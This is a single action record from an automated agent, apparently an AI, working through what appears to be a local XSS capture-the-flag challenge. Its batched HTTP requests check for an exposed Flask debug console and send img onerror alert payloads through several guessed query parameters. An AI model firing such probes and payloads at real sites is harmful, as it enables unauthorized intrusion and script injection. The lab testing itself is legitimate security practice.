# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, check if /console exists (debug mode), and try alternate parameter names or methods that might trigger success state","directly_call_identifier":"check_flask_debug_and_alt_paths","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32851","concurrent":5,"delay-seconds":0,"https":"auto","max-body-size":4096,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_CslN|\u003e\n/console\n/page\n/page?name=XSS\n/page?name=%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E\n/page?input=%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E\n/page?data=%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E\n/page?q=%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E\n/static/css/xss/xss7.css\n/static/css/xss/xss1.css\n/static/css/xss/xss2.css\n\u003c|TOOL_PARAM_paths_END_CslN|\u003e","redirect-times":0,"timeout":10}}
```

